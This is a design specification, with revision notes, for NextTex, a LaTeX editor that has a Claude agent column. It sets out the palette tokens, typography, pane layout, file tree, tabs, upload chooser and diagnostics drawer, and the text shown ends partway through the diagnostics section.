# NextTex, Design Specification

> This document is the reference for all front-end work. It was produced before
> implementation and the built UI is reviewed against it. When the implementation
> and this document disagree, that is a bug in one of them: decide which, and
> fix that one. Do not let them drift silently.

## 1. Design direction

> The rules a later change is held to are in `docs/style-guide.md`, written
> from the code at the end of the visual overhaul (September 2026). This
> file is the record of how the interface came to be what it is; that one
> is what to read before adding to it.

**The composing room.** The rendered PDF is the only white object the *app* chooses;
everything around it is the grey surround of a proofing table, and the only saturated colour
in the entire chrome is the pen the agent writes with.

> Revised. This sentence used to read "the only white object on screen", flatly, and §23
> records why it could not stay that way: a writer may now set the editor page to paper
> white, and three of them will. The rule the sentence was protecting is still the rule,
> the app is drawn on proofing grey and defaults to it, and nothing in the chrome is ever
> white, but the editor page is the one surface the writer may overrule, because the object
> it holds is the thing they are *making* rather than the thing they are *judging*. The
> claim is now about what the app picks, not about what can be on screen.

§23 also records the other half of the light theme, which is that it is no longer light all
the way through. The rail, the agent column, the status strip and everything that floats are
furniture, and they take the dark palette even while the theme is light, so the light theme
is a lit editor and a lit page set into dark furniture, rather than a cloud. This comes from the practice of judging
printed matter: you set proofs against a neutral mid-grey, never against white, because
white chrome around a white page makes the page stop reading as an object. It gives NextTex
a light theme no other code editor has, keeps the UI permanently subordinate to the typeset
page, and leaves violet free to mean exactly one thing: *Claude touched this*.

*Revised in the visual overhaul, 19 September 2026.* The dark furniture is
gone and the light theme is lit throughout: the rail, the agent column and
the strips on `--surface-2`, the editor on `--surface`, the page field on
`--surround`, all from the light palette. The argument above is about the
field the page lies on, which stays a neutral grey and still makes the page
read as an object; it was never about the rail, which does not touch the
page, and a light editor bracketed by two black columns read as dark mode
with a hole cut in it. Separation between chrome and editor is now a step
of tone rather than a change of palette, which is what the light surfaces
were re-stepped for in §2's table.

Relationship to NexusQC, the sibling app, is deliberate:

| Same hand | Different tool |
|---|---|
| One superfamily, sans + mono, no third face | Adobe Source (publishing lineage), not IBM Plex (corporate lineage) |
| CSS custom properties mapped through Tailwind `@theme inline` | Cool grey-blue surfaces and white work areas |
| 90–180 ms durations, nothing decorative | Blue indicates primary controls and the current selection |
| Dense 13 px instrument UI, semantic status colours | Light *and* dark, both authored; NexusQC is dark-only |

## 2. Palette

TexBang defaults to a white-base flat colour-block 2.5D theme (`tangerine-cloud`)
that avoids blue in favour of a crisp white canvas (`#FFFFFF` surfaces on `#F7F7F8`
surround) accented with burnt tangerine (`--pen`), deep teal (`--hint`), pale apricot
rail blocks (`--tint-a`), and warm sand header blocks (`--tint-c`). Sixteen curated
themes ship in `frontend/src/styles.css` and `frontend/src/themes.ts` (8 white-base
light themes, 4 gentle warm-paper light themes including the preserved `apricot-celadon`
palette, and 4 balanced neutral-graphite dark themes defaulting to `obsidian-ember`).
Depth comes from crisp solid borders (`--edge`), flat hard-edge offset ledges
(`--ledge`, `--pen-lip`, `--hint-lip`), and restrained colour-blocked zones
(`--tint-a`, `--tint-b`, `--tint-c`) with zero CSS gradients and weakened/zero blurry shadows.

The table below lists the default light (`tangerine-cloud`) and default dark (`obsidian-ember`)
tokens.

| Token | Light (`tangerine-cloud`) | Dark (`obsidian-ember`) | Use |
|---|---|---|---|
| `--surround` | `#F7F7F8` | `#151515` | Window frame and top/bottom chrome bands |
| `--surface` | `#FFFFFF` | `#1B1B1B` | Writing area and raised project cards |
| `--surface-2` | `#F5F6F7` | `#222222` | Sidebar drawer, AI column and input wells |
| `--surface-3` | `#E8EAEC` | `#2A2A2A` | Switch tracks, recessed wells and disabled states |
| `--ink` | `#1E2226` | `#F2F2F2` | Body text and headings |
| `--ink-2` | `#393F46` | `#CCCCCC` | Secondary labels and toolbar actions |
| `--ink-3` | `#575F69` | `#999999` | Metadata, file extensions and line numbers |
| `--control-line` | `#7E8690` | `#757575` | Input borders |
| `--pen` | `#9B3D0B` | `#DE9A84` | Primary actions, current selection and editor change markers |
| `--on-pen` | `#FFFFFF` | `#181818` | Text and icons on a filled primary button |
| `--hint` | `#0D6D69` | `#75BCA8` | Focus rings, interactive highlights and secondary markers |
| `--error` | `#A84770` | `#D98CA8` | Compile errors and destructive actions |
| `--warn` | `#7E6801` | `#C7A462` | Pending builds and permission requests |
| `--ok` | `#2F7829` | `#8EB070` | Successful builds and resolved changes |
| `--tint-a` | `#FEF3E7` | `#202020` | Activity rail, primary soft badges and warm zone blocks |
| `--tint-b` | `#F2F3F5` | `#1D1D1D` | Neutral proofing stage and calm backdrop zones |
| `--tint-c` | `#F8F4EA` | `#232323` | Accent headers, PDF offset back-sheets and highlight pills |
| `--edge` | `#CBD0D6` | `#383838` | Crisp 2.5D card and control outlines |
| `--ledge` | `#D5D9DF` | `#0D0D0D` | Solid hard-edge 2.5D bottom/offset extrusions |

Hover states use a neutral wash or subtle keycap lift. Selected files, active controls and
primary actions use `--pen`, while keyboard focus rings use `--hint`. Status indicators also
carry icons or text. The editor can inherit the active preset or use the White preference on
any shell. `--paper` stays white for a normally rendered PDF. Every one of the 16 themes
and the white editor ground is certified against WCAG 2.1 AA and OKLCh separation rules in
`frontend/src/contrast.test.ts`.

## 3. Typography

Google Fonts only. One superfamily, two roles.

- **Everything the interface says, Source Sans 3** (400/400 italic/500/600). Humanist,
  Adobe's publishing programme, drawn for small sizes, with genuine tabular figures. Not
  Inter. The roles are sizes and weights of this one face: `t-ui` 14/20, `t-meta` 12/16,
  `t-micro` 11/14 at 500, `t-ui-lg` 15/20 at 600, `t-display` 22/28 at 600, `t-prose`
  15/24 at 66ch for the agent's replies and the Markdown pane. Until the visual overhaul
  (19 September 2026) the agent's replies, the display headings and the project name were
  set in Source Serif 4, on the argument that everything the *machine* says is sans and
  everything that is *prose about a document* is serif. The writer found the serif dated
  and the two faces inconsistent, and chose one family throughout, with the hierarchy
  carried by size and weight; the serif is no longer loaded.
- **Editor and literal machine strings, Source Code Pro** (300 to 700, upright and italic).
  Chosen over JetBrains Mono because it shares the Source skeleton, and because **it ships
  no ligatures**. That is non-negotiable for LaTeX: `--` and `---` must never fuse on screen
  when they are en- and em-dash *source*.

**Every face this app asks for is a face it has loaded.** That sounds like a truism and was
not one. The editor sets a LaTeX comment in italic, and anything the grammar calls emphasis,
and for as long as that highlighting has existed no italic Source Code Pro was imported. A
browser answers a request it cannot meet by making an oblique: the upright outline put
through a shear matrix, which loses the hinting, throws the stems off the pixel grid and
skips the corrections a drawn italic carries in its round shapes. Nothing fails when this
happens. The text is simply a little worse, for years, and the place it shows first is a
comment, which is `--ink-3` on the brightest page the app offers.

The italics are imported now at all five weights, so the ladder is the same shape upright
and slanted and there is no weight where the two disagree about whether a face exists. The
second half is `font-synthesis: none` on `.cm-editor`: with the faces present it changes
nothing, and if one is ever dropped again the text stops rather than quietly degrades.
`frontend/src/fonts.test.ts` asserts the pairing, because the failure this is guarding
against is one nobody can see.

**Grayscale antialiasing belongs to the dark palette, not to the body.**
`-webkit-font-smoothing: antialiased` sat on `body` unconditionally. It throws away
subpixel rendering, which is a third of the horizontal resolution of every stem, and dark
type on a bright ground is exactly where that costs something: the strokes thin and the
page reads washed out rather than crisp. It is declared with each palette now, the way
`--nx-editor-weight-lift` is and for the same reason, so the editor's own ground decides
for the editor while the app decides for itself. Honest about its reach: Blink and WebKit
act on this property on macOS and nowhere else, so on Linux and Windows this changes
nothing at all.

**The gutter is set at a whole number of pixels.** Its size is 0.82 of the text it numbers,
which the stylesheet used to work out itself, putting the line numbers at 11.07px at the
default size and at a fraction of a pixel at every other stop on the ladder. A glyph set at
a fractional size lays its stems across pixel boundaries, and at eleven pixels there is not
enough glyph left to survive it. `applyAppearance` rounds and stamps `--nx-editor-gutter`,
so there is no CSS feature to fall off and a whole number to assert.

**Three things were measured and left alone**, and are recorded here so they are not
measured again. `e2e/shots/text-clarity.spec.ts` renders the same comment-heavy source
across the grounds (six then, two since the overhaul) at one and two device pixels, which is how these were decided; the
caveat in its header is that headless Chromium has no LCD subpixel antialiasing, so it
compares weight, fit and letterform honestly and subpixel rendering not at all.

- The **weight lift** of 100 on the light grounds was compared against 0 on pure white. At
  400 the prose reads thin against a page that bright, which is the effect the lift exists
  to answer, so it stands at 100 on all four light grounds.
- The **active line wash** is 7% of `--ink-3`, which darkens a bright ground where it
  lightens a dark one. On white that is `#F3F4F3`, taking the prose from 18.9:1 to 17.8:1
  on the one line being typed. That is not a legible difference and it is the conventional
  treatment; it stands.
- **13.5px** is the only fractional stop on the size ladder. 14px is crisper, and it is
  crisper because it is bigger, which is a different offer from a clearer one. The ladder is
  unchanged; the gutter above was the part of this worth fixing, because its size is derived
  rather than chosen and nobody sees the number.

**The mono rule:** monospace means "this is a literal string the machine produced or
consumes": a git SHA, `file:line`, a shell command, a log excerpt, a filename in a chip.
Merely numeric metadata (word counts, build times, diff counts) stays in Source Sans 3 with
`font-variant-numeric: tabular-nums`. No monospace as decoration.

| Role | Family | Size / line-height | Weight / tracking |
|---|---|---|---|
| `micro`: counts, badges, timestamps | Source Sans 3 | 11 / 16 | 500, `+0.004em`, tnum |
| `meta`: secondary labels, tab titles, diagnostic messages | Source Sans 3 | 12 / 18 | 400 |
| `ui`, the default: tree rows, buttons, permission headline | Source Sans 3 | 13 / 20 | 400 (500 buttons) |
| `ui-lg`: pane headings, project name | Source Serif 4 / Sans 3 | 15 / 22 | 600 |
| `prose`: agent messages | Source Serif 4 | 14.5 / 23.5 (1.62) | 400, max 68ch |
| `code`: CodeMirror | Source Code Pro | 13.5 / 1.63 | 400 plus the page's lift |
| the editor's gutter | Source Code Pro | 0.82 of the text, rounded: 11 at the default | 400 |
| `code-sm`: log excerpts, diffs, chip filenames | Source Code Pro | 12 / 18 | 400 |
| `display`: empty states, first-run setup only | Source Serif 4 | 22 / 28 | 600, `-0.01em` |

No all-caps tracked labels anywhere. Sentence case throughout, including buttons.

## 4. Layout

One `100dvh` shell, `overflow: hidden`, four columns with three drag handles. Handles are a
1 px `--line` rule with a 9 px invisible hit zone, 24 px on a coarse pointer; `col-resize`
cursor; double-click resets to default; widths persist to `localStorage` per project, at
the end of a drag and at a reset alike (a reset went unstored, so a reload undid it;
`remembered-layout.spec.ts` drags, resets and reloads).

| Pane | Default | Min | Max |
|---|---|---|---|
| Rail | 240 px | 180 px | 400 px |
| Editor | flex | 420 px |, |
| PDF | flex (splits remaining 50/50 with editor) | 320 px | the pair less the editor's minimum |
| Agent | 380 px | 320 px or the maximum if narrower | 80% of the viewport |

The agent column has a draggable left edge in both layouts. Arrow keys move
it 16 px, or 64 px with Shift. Enter or a double-click restores 380 px. The
project remembers the chosen width. Zooming the interface or shrinking the
window caps the visible width at 80% of the current viewport and preserves
the saved width for when there is room again. The same agent views remain
mounted through every change of size and dock position.

The layout uses these breakpoints in shell pixels.

- **≥ 1400 px**: the agent docks alongside the source and preview. When a
  drag reaches their minimum widths, the rest of the agent panel extends
  over them. Dragging back uncovers the panes at their previous split.
- **1100–1399 px**: the agent opens as a resizable overlay from the right,
  with no scrim. The rail stays docked.
- **< 1100 px**: rail auto-collapses.
- **< 900 px**: editor and PDF become a two-item segmented toggle, in the *tab
  bar* rather than the status strip: the strip is 26 px and already drops
  segments at that width, and a control that appears only when it has room is
  not a control. Only
  one is mounted.

**Rail collapse is to a 26 px strip carrying one label, not to an icon bar.**
This section originally said zero, and the build does not: collapsing to
nothing leaves no way back except a keyboard shortcut, which is the same hole
the agent button had. What is rejected is the *icon bar*, a 40 px activity
bar is VS Code's shape
and a default. Cmd-B hides the rail entirely; the project name then moves to the left end of
the tab bar as a non-closable chip with the switcher chevron, and the git dirty count moves
into the compile status strip as `main +4`. Nothing is lost and the editor gains 240 px.

*Reversed in the visual overhaul, 19 September 2026, at the writer's request.* The rail is
an activity bar and one drawer. The bar is a 44 px column on `--surface-2` at the far left,
always on screen, with a 32 px icon button per drawer in this order: Files, Sections,
Search, Papers, History, Git, Before you submit, Deleted; Settings is pinned at its bottom
and is the one door to the settings inside a project. One drawer shows the chosen
instrument at full height, with a heading row (the title at `t-ui-lg`, the count or the
quick actions beside it) and the instrument's body as the drawer's one scroll box; a second
press on the drawer's icon folds it, and the choice is kept per project under
`nexttex.drawer.<id>`, Files by default. Below 1100 shell pixels the drawer overlays the
panes at the bar's edge instead of taking a column, and the bar stays. History left its
dock beside the editor to be a drawer like the rest; What Claude reads stood on the bar as
a ninth button until the column's rebuild took it in as a view (§50). The title bar is full width above
everything, 40 px on `--surface-2`: the project and its switcher at the left, Share,
Download and the drawer's fold at the right. The writer's reason for the bar, on the
record: a project is either many short files (a folder per job listing) or one or two long
files with a large figures folder and many sections, so either the tree or the outline
stays open for long stretches and neither may push the other out. What keeps it from
reading as VS Code: the bar sits on the same plane as the drawer rather than being a darker
strip, its icons are the one hand-drawn set at one stroke weight, nothing on it carries a
badge or a coloured dot, and the active button is marked by ink weight and the wash.

The four instruments the drawer holds besides Files, History, Papers and the repository
are drawn from one set of furniture, as the direction page's drawer round has them.
Sections lists its headings as 30 px rows at 16 px per level, the pen dot on the heading
under the caret, a heading whose file is not in the project yet greyed with the reason as
its tail, and one sentence at the foot; its counts left the heading, since the rows are the
count. Search is the kit's field with Aa and .* inside it, a summary line with Replace
beside it, and the hits grouped under file rows, each hit its line number and the match on
the hint wash, with a % marker for a hit in a comment; empty, it says how matches are
grouped. Deleted never hides itself: empty, it is one sentence; otherwise rows with the
file's mark, the time at rest giving way to Restore and Delete under the pointer, and
"Empty the trash" as one quiet action at the foot. Before you submit reads as one sentence
and Check when nothing has been checked; afterwards the line with Check again and Copy all,
what was read on its own line, Page limit and Blind review as lines with the kit's field
and switch, and the findings grouped under headings with their counts, each on a grid with
its severity bar, its message and its place in the mono, opening on the wash with "What to
do".

Papers is rebuilt whole rather than restyled, because the drawer round found it "very
unintuitive": a section that hid itself until a `.bib` existed, a search box over a
separate DOI box, and a folder scan whose outcome was a count of "not identified" files.
The drawer never hides itself now. Empty, it is one sentence and "Read a folder of PDFs";
a bibliography with entries NextTex did not put there and nothing searched or read says
what the file holds instead, since "nothing yet" would be untrue of it; and neither is
drawn before the server has said which is true (§58). Reading a folder
is the heading row's one icon button, as the page draws it. One field takes a search
phrase or a pasted DOI, with the publisher chooser appearing inside it once there is
something to ask: a string starting `10.`, with or without the `doi.org/` a paper's page
puts in front of it, goes to the resolver and comes back as one row, anything else to the
chosen publisher.
Each result is a row with its title and "First et al., year, journal", both of two
authors named as the page names them; resting the pointer
on it for 400 ms opens a card beside the drawer with every author, the venue and year, the
DOI in the mono and the abstract where the publisher returned one (Crossref sometimes,
OpenAlex as an inverted index the server rebuilds, Semantic Scholar usually), clamped to
six lines. Add sits on the row and becomes "added as Key" once done, so the key can be
typed at once. A folder's outcome reads as prose under a group heading naming the folder
with the count added at its right: "2 were already in the bibliography. 2 PDFs carry no
DOI NextTex could find:", and the leftovers are rows with the file's mark and "Give a DOI"
under the pointer, which opens a field under the row; "Forget these" clears them. The
words "not identified" and "unidentified" have left the interface; "Forget these" under
the rows, which the page did not draw, is the one way to clear them. "Check the
bibliography against its records" is the foot's one quiet action, there whenever there is
a bibliography to check.

A file the editor cannot edit has a card, raised by the writer in the same round. Resting
the pointer on a tree row for an image, a PDF used as a figure or any other binary for
400 ms, or moving the keyboard's focus to it, opens a card beside the row: a thumbnail in
a 3:2 box on white whatever the theme, since a figure is drawn for a white page, the
file's name, and one line with its size in pixels (points, for a page), its size in
bytes and its folder, "1200 × 800, 145 KB, in figures". PNG, JPEG, GIF, WebP and SVG are
the file itself; a PDF is its first page, drawn by the pdf.js the preview loads; anything
else is the name and the size alone. It sits under the row's left edge, 48 px in, and
moves above the row when the window has no room beneath. It takes no pointer events and
has no controls, so it never sits between the pointer and the row; it goes when the
pointer leaves, a key is pressed, the tree scrolls or a drag starts. A wheel or touch
gesture in the editor also dismisses it. Restoring the editor position in the
background keeps the card open. On devices without hover, the card stays closed and the
row's actions button is the way to the file there. A text file opens nothing, since the
editor is where it is looked at.

**Spacing scale:** 2 / 4 / 6 / 8 / 12 / 16 / 24 / 32; everything quantises to 4. Interactive
row heights: 26 (resolved cards), 28 (diagnostic rows, buttons, status strip), 30 (tree
rows and every drawer row, since the overhaul), 36 (tabs). Pane padding 8 horizontal / 6 vertical: this is an instrument, not a
document.

**Radius is a hierarchy, not a constant:** 0 on panes and drawers, 3 px on rows, chips,
buttons and inputs, 5 px on cards. No shadows anywhere except the dark-mode PDF page and the
slide-over.

**Diagnostics live in a drawer scoped to the editor pane**, docked below the status strip:
not full-width, not inside the Claude panel. Height 0 when clean; 168 px (six rows) when
open; drag to 320 px.

**It never opens itself.** This section specified an auto-open on the first build that
produced errors, and the implementation deliberately did not do it. The build fires 1.6
seconds after you stop typing, which is very often mid-thought, and a list of errors
jumping up over the document at that moment, about a sentence you already know is
unfinished, is the most irritating thing this app could do. The strip says `2 errors` and
the gutter marks the lines; opening the drawer is the reader's decision. When it does
open, the first thing in it is the plain-English explanation of the *first* error, which
is the one worth reading.

The strip and the gutter carry the news instead, which is the general rule: say it where
the writer already is, and let them come to the detail.

*Revised in the visual overhaul, 19 September 2026.* The tray is drawn as the direction
page has it: no rule above (the drag handle is the divider), a 32 px header on
`--surface-2` with the summary, the document filter when there is more than one document
and Close; "Start here" and the shell escape question as cards on `--surface-2` with the
card radius rather than bands with rules; rows on a grid, the 3 px severity bar with a
2 px radius, the line number in the mono, the message in `--ink`, and at the right the
file in the mono only when it is not the one in front, replaced under the pointer by Fix
and Copy, the two sharing one slot so the row never moves; the open row and the chosen
row on the wash, with the explanation, the context and the raw log under the message in
the row's own columns. The kit's ghost Button carries Install, Allow and "Show the raw
log". The row's disclosure chevron is gone: the row opens on a click, and the wash says
which one is open.

## 5. Component specs

### File tree row

26 px tall. `padding-left: 10px + depth × 13px`: 13 px is the width of a Source Sans
lowercase *n* at 13 px, so indentation reads as a typographic quad rather than an arbitrary
gap. A 16 px left slot holds an 8 px chevron on folders, nothing on files.

**No file-type icons.** The filename carries its own kind typographically: stem in `--ink`,
extension in `--ink-3`, `02_theory` `.tex`. That reads as a name rather than a path and
scans faster than a colour-coded icon set.

States: rest transparent; hover `--surface-2` with no transition; **active file**
`--surface-2` plus a 2 px `--pen` bar flush against the row's left edge, full height, square;
keyboard focus a 1 px inset `--pen` outline; folder drag-over gets `--pen-wash` fill, a
1 px `--pen` bottom border and the open-folder glyph, for a row from the tree and for
files from the desktop alike (§39). Fill radius 3 px.

Right slot (16 px), in priority order: error count in `--error` micro; unsaved dot (5 px
solid `--ink-2`); git status letter (`M`/`A`/`?`) in `--ink-3` mono 10 px. On row hover that
slot becomes a `⋯` opening, in order: rename, move to…, history, delete version history…,
download, upload here, new file here, new folder here, move to trash. Four items appear
only where they can work and are absent otherwise: *add papers from a folder…* on a
`.bib`, *plot this…* on a dataset, *set as main document* on a `.tex` that is not already
it, and *preview this document* or *stop previewing* depending on which side of the
preview strip the file is on. (This paragraph described a menu of *rename / duplicate /
download / delete / new file here* for some time after the built menu had stopped matching
it, which is the sort of drift this document exists to avoid, and it then drifted twice
more in the correction. It called Duplicate a thing that had been specified and left
unbuilt, by which time it was built, on the tab strip's menu rather than in the tree, over
`POST /duplicate`, with `docs/architecture.md` describing it at length. And the list it gave omitted *delete
version history*, which is the one item on that menu a writer cannot undo.) **Rename is inline**: the label becomes an input in place, same font, same
position, 1 px `--pen` underline, Enter commits, Escape reverts. Never a modal.
A right-click on the row opens the same menu at the pointer, and Shift-F10 or the Menu
key opens it under the `⋯`; section 90 has the rule.

Drag-drop upload highlights the target folder row only, never the whole panel. The project
root has no row, so a drop aimed at it, on the empty area below the tree, or on the Files
bar: highlights the **Upload button** instead, which stands in as the root's row.

**Dragging.** A row is draggable onto any folder, and onto the Files bar for the project
root. The row being dragged drops to 50 % opacity so the gesture has a visible subject; the
folder under the pointer takes the same `--pen-wash` fill and `--pen` underline a file drop
from the desktop gets, because to the writer they are the same act. A destination that
cannot take it, the folder itself, its own descendant, or the folder it already sits in,
shows no highlight at all and the cursor says *no*: refused while it is being dragged
rather than attempted and reported.

### Reading mode and writing mode

A **double click on a pane's header gives that pane the window**, and a second double click
restores the layout exactly as it was rather than unfolding everything. A writer who had
the agent hidden before they started reading does not want it back for having read a page.
The preview's header and the source's tab strip both do this; the agent's does not, because
a column of conversation with nothing to converse about is not a mode anybody wants.

The two modes are not symmetric. **Reading folds everything but the page.** **Writing folds
everything but the source and the file list**: somebody writing is still moving between
chapters, and a mode that hides the way to the next one is a mode they leave immediately;
somebody reading the typeset page has nothing to navigate to. Writing mode brings the file
list back even at a width where the window had folded it away on its own, because asking
for the mode is an explicit request for it, and leaving the mode gives the window its
own behaviour back.

It is deliberately **not persisted**. What reaches `localStorage` is the arrangement the
writer chose, so a reload in the middle of a mode comes back to their real layout rather
than to a collapsed window with no memory of what preceded it. Folding anything by hand
ends the mode for the same reason: the layout it would restore is no longer the one they
left.

A **single click on the same headers folds that pane away**, which means one target answers
two gestures, and the fold has to wait 250 ms to find out which it is. That is the shortest
wait that does not turn a deliberate double click into a fold followed by a mode. The
agent's header, which has no second gesture, folds immediately.

**On both panes the target is the tab in front, and the empty run of the strip** (§33).
For a year the source pane's target was the empty run alone, never a tab, on the reasoning
that it was the only part of the row that was not already something, and that its
shrinking to nothing as tabs filled the strip was right rather than a limitation. A resume
project with a dozen variations open changed the writer's mind: there was no run left on
either pane, and they asked for the tab in front to carry the gesture. A click on any other
tab is still only a selection, and a double-click on one selects it and folds nothing.
Below 900 px, where the two panes share one view, neither gesture exists: there is nothing
to fold them into.

**Each mode has a key**, `⌘⌥R` for reading and `⌘⌥E` for writing, the same key again giving
the layout back (§32). They were added as the route that never shrinks, when the strip full
meant no run left to double click; they stay, because a key is a good route whether or not
the gesture has a handle.

### Files bar

26 px, directly under the 32 px project header, and the header's bottom rule moves down
onto it so the two read as one masthead rather than two stacked bands. Fill is `--surface`,
the same plane as the tree: `--surface-2` is the tree row's own hover fill, and a permanent
band of it above rows that hover to it reads as a stuck hover.

Three controls, abutting, no gap, in the header's own button style (`quiet t-micro
h-[26px] rounded-[3px] px-2`): **New file**, **New folder**, **Upload**. A container query
shortens the first two to *File* and *Folder* below 208 px; both short forms are substrings
of the accessible name, so a spoken command matching what is on screen still works. A 22 px
magnifier sits at the right end, past the spacer, and opens the filter row below.

It exists because the alternative was a reachability hole rather than a convenience gap.
Every file operation hung off a row's `⋯` menu, so there had to *be* a row: a new project is
created as one empty document, and its first folder could only be made by opening the menu
on `main.tex` and knowing that "New folder here" resolves to the folder containing it. The
cost is one tree row of a rail that is usually 800–1000 px tall.

The bar does not grow. No collapse-all, ArrowLeft already collapses a folder.

**The filter row.** One 26 px row under the bar, shown only when the magnifier is pressed:
a full-width borderless input on `--surface-2` reading *Find a file*, with a match count in
`t-micro` at the right. Typing filters the tree to the matching rows and the folders on the
way down to them, drawing every folder open without touching what the writer had collapsed
, so clearing the box gives back the tree they had rather than one unfolded on their
behalf. Escape clears the query, and Escape again closes the row and returns focus to the
tree. Rows keep their ordinary indent and typography; there is no match highlight, because
`--pen` means *the agent touched this* and a second accent would be a new colour. A query
that matches nothing gets one `t-meta` row saying so, in the writer's own words back to
them.

### Upload chooser

A popover (`fixed`, 264 px, radius 5, `shadow-float`) rather than a modal.
`role="dialog"` without `aria-modal`, because the page behind it stays live and is not
inert; focus is not trapped, and Escape, Cancel or a click away all discard the picked
files and return focus to whatever started the upload.

This section used to say "never a modal: this app has none", and other sections cited
it. It was already untrue when it was written: access and sharing are both `aria-modal`
sheets over an `.nx-scrim`, and settings joined them when it outgrew its popover. So the
rule is narrower and it is the useful one. **A surface is modal when the thing it is
about is the whole of what you are doing**, setting a password, sharing a project,
changing how the application looks, and not otherwise. The upload chooser is not: it is
a step in an action that started in the file tree and ends there, and the tree behind it
is what the writer is choosing a destination in. A modal is also a promise that one
outside click will not both dismiss the surface and press what is under it, which is why
they are for surfaces with consequences and not for menus.

**The file picker opens first, and this appears afterwards.** Asking "which folder?" before
a file has been chosen is two deliberate steps every time; asking after means the popover
already knows the filenames, so *where* and *one of these already exists* are answered in
one surface instead of a wizard. It therefore only appears when there is something to ask:
a file dropped on a folder has named its destination by being dropped there and goes
straight in unless a name collides.

Inside: a heading naming the file or counting them; a destination row that expands a
`role="listbox"` of every folder, indented on the tree's own 13 px quad, selection following
focus, with **New folder here** below a rule as a plain button outside the list; a manifest
of one 22 px row per file, each with a `Skip` toggle; and, only when something collides, a
count, a two-button group (**Replace** / **Keep both**) and a line saying what that will do.

**Replace is the default.** The dominant case is re-exporting a figure, and it is only a
safe default because what it replaces is now kept. "Keep both" as a default quietly fills a
thesis with `plot (2).png` and then compiles the wrong one.

**Each row says the name it is about to be given.** The rows already said which files
collided and whether they would be replaced or kept, but "keeps both" does not say what
the file will be called, and the line underneath could name it only when exactly one file
collided; every other case got "The new ones come in numbered", which is the question
answered with the fact that it has an answer. The names are worked out in order, because
the answer for one upload depends on the ones before it: uploading `plot.png` and
`plot (2).png` into a folder that already holds `plot.png` gives the first of them the name
the second already has, and two rows each computed against the folder alone would both
promise `plot (2).png`.

### Editor tab

32 px tall, 10 px horizontal padding, max 200 px, and a tab squeezes to 72 px before the
strip overflows, the way a browser's do (§32; it was a fixed 96 px minimum). Label at
`meta` 12 px, stem `--ink` on the tab in front and `--ink-2` on the others, extension
`--ink-3`; overflow truncates the **stem from the middle** so the extension survives:
`04_o-nitro…mics.tex`. One component draws the tab for both strips, `TabStrip` in one
`PaneHeader` (§33), so none of this can differ between them.

Tabs are separated by 1 px `--line` rules, not pills. The **active** tab takes `--surface`
(identical to the editor body, so it merges into the canvas), carries a 2 px `--pen` bar
along its *top* edge, and has no bottom border. Inactive tabs sit on `--surface-2` with a
1 px bottom line. A file with errors turns its extension `--error` and puts the count after
the label, as a number rather than a coloured dot, because the number says the same thing
without depending on being able to see the colour. Middle-click closes. Overflow scrolls
horizontally with a hidden scrollbar, under a wheel turned over the strip as well as by
trackpad, plus a 24 px count at the right of the tabs out of sight; pressing it lists them
and choosing one brings it in front, and the strip follows the tab in front (§32). The
preview strip is the same object, with the same count, list and wheel. **The tab in front
is the pane's header** as well as a tab (§33): a click on it folds the pane and a
double-click gives the pane the window, the gestures the empty run of the strip carries,
because a writer with a dozen files open has no empty run left.

**There is no dirty state on a tab**, and this section described one for two rewrites after
it stopped being true. It said the close × was replaced by a hollow `--ink-2` ring while a
file was unsaved. A keystroke goes into the shared document as it is made and the server
writes it out a moment later, so "typed but not written" is false at every moment anybody
could look at it, and the ring it specified could never have appeared.

Tab switching is instantaneous: content swaps in the same frame, no crossfade.

*Revised in the visual overhaul, 19 September 2026.* The row is 36 px on `--surface-2`
with no rule under it and none between the tabs; the tabs sit 2 px apart at 12 px
padding, at `t-ui` 14 px. The tab in front is told by ink weight (500, `--ink`) and a 2 px
ink underline drawn as an inset shadow, so it takes no height from the row; the others are
`--ink-3` with the extension in `--ink-3` (`--ink-2` on the tab in front), and hover is
the wash. The 2 px `--pen` bar the tab in front used to carry along its top edge is gone:
the pen is reserved for a tab whose file Claude is editing in the turn that is running,
a 2 px pen underline fed by `turnEdits` in the store, which the `edit` event fills and the
next turn empties. The close control shows on the tab in front and the hovered one only,
and always on a finger. The count of tabs out of sight reads "+3" in the third ink with no
box of its own. The preview's tabs carry their build dot before the name, 6 px in `--hint`
while compiling and a hollow ring while stale. The empty run and the tab in front remain
the pane's handle.

**Right-clicking a tab opens a menu**: *Close the others*, *Close all to the
right*, *Close all*, a rule, then *Duplicate* and *Download* (§39), each acting on the tab
that was right-clicked. It was the tab in front only for a long time, on the reasoning
that a menu on any other tab would have to say which file it meant; since 4.11.0 it does
say, in a header line naming the file, and every tab has it (§90). A right-click on the
empty run is left entirely alone, browser menu and all, since taking that away without
putting something in its place is a loss for nothing. *Close the others* is disabled rather than absent when it is the
only tab open, and *Close all to the right* when the tab is the last; the panel is
`position: fixed`, not absolute, because the strip is a horizontal scroll box and would
clip it, which is the same bug the file tree's row menu hit inside its own.

The menu claims `role="menu"` and keeps the promise, through `menu-keys.ts`: focus on the
first row when it opens, arrows that walk and wrap, Escape. It did not claim the role for
two rewrites, with the file tree's reasoning that a column of buttons should not, and the
preview strip's menu did; §33 gave the two one component, and one answer.

**The preview strip's tab in front has the same menu**, minus *Duplicate*, which is about a
file and not a build, plus *Download PDF*, which is about a build and not a file: *Stop
previewing the others*, a rule, *Download PDF*. *The others* leaves the tab the menu was
opened on, and is disabled when it is alone; there is no *all*, because there is no main
document that stays regardless and the last tab on the strip cannot go (§33). *Download
PDF* fetches that document's own PDF, named after its file, through the same route the
downloads menu uses with `document` naming which. Stopping a preview, by its close
button or by *the others*, closes the source tabs of that document as well, and a
document the strip got by following an opened file leaves when its last file closes;
§34 has the rules and what they refuse to touch.

*Duplicate* copies the file beside itself as `name (copy).ext`, the same naming rule the
trash and the upload chooser use, so there is one implementation of it and no second one
free to drift. It does not open the copy and does not move the view: a duplicate that
steals the pane is a surprise in the middle of editing the original. What it does do is
open the tree's folders as far as the copy and flash its row, because the tree opens
collapsed and a file nobody can see is a menu item that appeared to do nothing. The
file tree's row menu offers it too, since the backlog run; §36 says why it took a
second asking.

### Diagnostic row

28 px collapsed. Grid:
`[3px severity bar] [40px line no.] [8px] [message, flex] [file, auto] [Fix, on hover]`.

Severity bar is a 3 px full-height rule in `--error` or `--warn`: no icons, no badges. Line
number is Source Code Pro 11 px, tabular, right-aligned, `--ink-3`. Message is `meta` 12 px
`--ink`, single-line truncated. If the diagnostic is in a file other than the active one,
the filename appears at the right in `micro` `--ink-3`.

Hover: `--surface-2` fill; the left gutter reveals a disclosure chevron. Click jumps the
editor to the line and flashes it. Selected row keeps a 2 px `--pen` left bar. Expanded, the
row grows to show up to 3 lines of raw TeX log in Source Code Pro 12/18 on `--surface-2`
